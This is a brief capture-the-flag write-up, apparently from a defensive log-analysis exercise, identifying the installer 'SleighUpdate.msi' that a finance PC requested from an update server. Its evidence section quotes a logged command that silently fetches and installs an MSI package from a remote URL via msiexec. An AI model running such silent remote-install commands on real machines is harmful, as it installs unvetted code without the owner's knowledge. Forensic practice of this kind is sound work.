## Door 10: The Workshop | Chapter 2: For Sale | 20 points

- **Question:** Which installer package did the finance PC ask the update server for? (file name)
- **Status:** solved
- **Time:** 10:13-10:16 (3 min)
- **Flag:** SleighUpdate.msi

### What worked

I used Explorer with the data source set to All and the search term `"msi"`. It returned 7 events.

![Explorer query](../screenshots/c2-d10-query.png)

### Key evidence

- **Logged:** 2026-11-04 13:41:20 Danish time
- **User (`logonUser`):** Administrator
- **Host (`endpointHostName`):** DESKTOP-S0LRJ3V
- **Command (`objectCmd`):** `"msiexec.exe" /i https://temper/api/lab-sink/probe?variant=msi&file=SleighUpdate.msi /qn`

![Installer name in objectCmd](../screenshots/c2-d10-answer.png)

### Dead ends

None.

### Lesson learned

None.